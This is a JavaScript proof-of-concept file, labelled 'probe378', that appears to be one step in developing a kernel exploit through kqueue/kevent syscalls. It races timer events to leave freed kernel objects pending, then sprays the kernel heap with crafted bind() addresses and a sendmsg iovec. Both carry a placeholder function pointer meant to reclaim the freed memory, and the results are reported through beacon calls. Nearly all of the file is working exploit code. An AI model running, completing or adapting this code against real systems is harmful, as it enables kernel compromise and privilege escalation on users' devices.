// probe378 — tie the canary to the PROVEN probe372/377 burst.
//
// probe377 had poll=64 (the burst left 64 head hooks pending) but the separate
// canary burst did not fire. So use the proven burst itself:
//   arm K spread timers -> close -> armD (consumes the first 64 head hooks,
//   giving the 64/64 oracle) -> bind(104) x16 -> blocking sendmsg(112).
// The iov/bind chunks now target head hook #65, whose task is still pending.
// bind namelen=104 is the hook's exact malloc size, so it tests the zone
// boundary independently of the 112-byte iovec.
//
// R0  kqA, kqC1, kqD, AF_INET DGRAM socket, socketpair
// R1  SO_SNDBUF/SO_SNDTIMEO, fill the socketpair
// R2  uniform calibration on kqA, close
// R3  burst + close + armD + 16 x bind(104) + blocking sendmsg
// R4  poll kqD (diagnostic; >0 means the burst was live)
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socketpair: 135, setsockopt: 105, sendto: 133, sendmsg: 28, socket: 97, bind: 104 };
const CLOCK_MONOTONIC = 4;
const K = 1200, M = 64, BASE_NS = 100000, CAL_NS = 200000, NB = 16, SA_LEN = 104;
const P378_SOL_SOCKET = 0xffff, P378_SO_SNDBUF = 0x1001, P378_SO_SNDTIMEO = 0x1005, P378_MSG_DONTWAIT = 0x80;
const T_FUNC = 0xffffffffdeadbeefn;
const CANCEL = ((1n << 64n) - T_FUNC + 1n) & 0xffffffffffffffffn;
let ch = 0, tsArr = 0, chOri = 0, evbuf = 0, tsLong = 0, clk0 = 0, clk1 = 0;
let sv = 0, iov = 0, msg = 0, sndbuf = 0, timeo = 0, sa = 0;
let kqA = -1, kqC1 = -1, kqD = -1, bsock = -1, sv0 = -1, sv1 = -1;
let aNs = 1000, calOk = -1, calArm = -2, calCls = -2;
let arm1 = -2, cls1 = -2, armD = -2, bnd = -2, sm = -2, eR = -1, nev1 = -2, nev2 = -2;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function fillCalib() {
  for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
  fillkev(ch, K, 0x1000, 0);
  for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
}
function fillBurst() {
  const a = Math.max(1, Math.round(aNs));
  for (let i = 0; i < K; i++) {
    let d = BASE_NS + (K - 1 - i) * a;
    if (d > 900000000) d = 900000000;
    setTs(tsArr + i * 16, 0, frac64(d));
  }
  for (let i = 0; i < K; i++) {
    const b = ch + i * 0x20;
    write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsArr + i * 16);
    write64(b + 0x18, 0n);
  }
}
function buildIov() {
  for (let j = 0; j < 7; j++) { write64(iov + j * 16, 0n); write64(iov + j * 16 + 8, 0n); }
  write64(iov + 0 * 16, ch);       write64(iov + 0 * 16 + 8, CANCEL);
  write64(iov + 5 * 16, ch);       write64(iov + 5 * 16 + 8, T_FUNC);
  write64(iov + 6 * 16, ch);       write64(iov + 6 * 16 + 8, 0n);
  write64(msg + 0x00, 0n); write32(msg + 0x08, 0);
  write64(msg + 0x10, iov); write64(msg + 0x18, 7n);
  write64(msg + 0x20, 0n); write32(msg + 0x28, 0); write32(msg + 0x2c, 0);
}
function buildSa() {
  for (let i = 0; i < SA_LEN; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, 2);
  write8(sa + 2, 0); write8(sa + 3, 80);
  write8(sa + 4, 192); write8(sa + 5, 0); write8(sa + 6, 2); write8(sa + 7, 1);
  write64(sa + 0x58, T_FUNC);
  write64(sa + 0x60, 0n);
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  chOri = malloc(M * 0x20);
  evbuf = malloc(M * 0x20);
  tsLong = malloc(16); clk0 = malloc(16); clk1 = malloc(16);
  sv = malloc(8); iov = malloc(112); msg = malloc(0x30);
  sndbuf = malloc(8); timeo = malloc(16); sa = malloc(SA_LEN);
  write32(sndbuf, 1024);
  write64(timeo, 0n); write64(timeo + 8, 200000n);
  setTs(tsLong, 99, 0n);
  buildSa();
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqC1' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'bsock' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sv], tag: 'socketpair' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    const plan = [
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P378_SOL_SOCKET, P378_SO_SNDBUF, sndbuf, 4], tag: 'sndbuf' },
      { rax: SYS.setsockopt, address: t.syscall_wrapper, args: [sv0, P378_SOL_SOCKET, P378_SO_SNDTIMEO, timeo, 16], tag: 'sndtimeo' }];
    for (let i = 0; i < 8; i++) plan.push({ rax: SYS.sendto, address: t.syscall_wrapper, args: [sv0, ch, 4096, P378_MSG_DONTWAIT, 0, 0], tag: 'fill' + i });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 2) {
    fillCalib();
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 3) {
    fillBurst(); fillkev(chOri, M, 0x7000, tsLong); buildIov(); buildSa();
    const plan = [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC1, ch, K, 0, 0, 0], tag: 'arm1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqC1], tag: 'close1' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, chOri, M, 0, 0, 0], tag: 'armD' }];
    for (let i = 0; i < NB; i++) plan.push({ rax: SYS.bind, address: t.syscall_wrapper, args: [bsock, sa, SA_LEN], tag: 'bind' + i });
    plan.push({ rax: SYS.sendmsg, address: t.syscall_wrapper, args: [sv0, msg, 0], tag: 'sendmsg' });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 4) return [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'poll1' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  return [
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqD, 0, 0, evbuf, M, 0], tag: 'poll2' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) {
    kqA = num(v[1]); kqC1 = num(v[2]); kqD = num(v[3]); bsock = num(v[4]);
    try { sv0 = read_uint32(read_memory(sv, 4, 's'), 0); sv1 = read_uint32(read_memory(sv + 4, 4, 's'), 0); } catch (x) {}
    return false;
  }
  if (R === 1) { beacon('P378S', `sv=${sv0},${sv1}|bsock=${bsock}`); return false; }
  if (R === 2) {
    calArm = num(v[2]); calCls = num(v[4]);
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1t = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1t - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else { calOk = 0; }
    } catch (x) { calOk = -1; }
    beacon('P378CAL', `arm=${calArm}|close=${calCls}|ok=${calOk}|a=${aNs.toFixed(2)}ns`);
    return false;
  }
  if (R === 3) {
    arm1 = num(v[1]); cls1 = num(v[2]); armD = num(v[3]);
    bnd = num(v[4]); sm = num(v[4 + NB]);
    const ep = v[5 + NB]; if (ep !== null && ep !== undefined) eR = errnoAt(ep);
    beacon('P378B', `kq=${kqA},${kqC1},${kqD}|a=${aNs.toFixed(1)}|arm1=${arm1}|close1=${cls1}|armD=${armD}|bind=${bnd}|send=${sm}|errno=${eR}`);
    return false;
  }
  if (R === 4) { nev1 = num(v[1]); beacon('P378P1', `n=${nev1}`); return false; }
  nev2 = num(v[1]);
  beacon('P378P2', `n=${nev2}`);
  return false;
}
function poc_finish() {
  beacon('P378', `kq=${kqA},${kqC1},${kqD}|cal=${calOk}|a=${aNs.toFixed(1)}ns|burst=${arm1},${cls1},${armD}|bind=${bnd}|send=${sm}|e=${eR}|poll=${nev1}/${nev2}`);
}
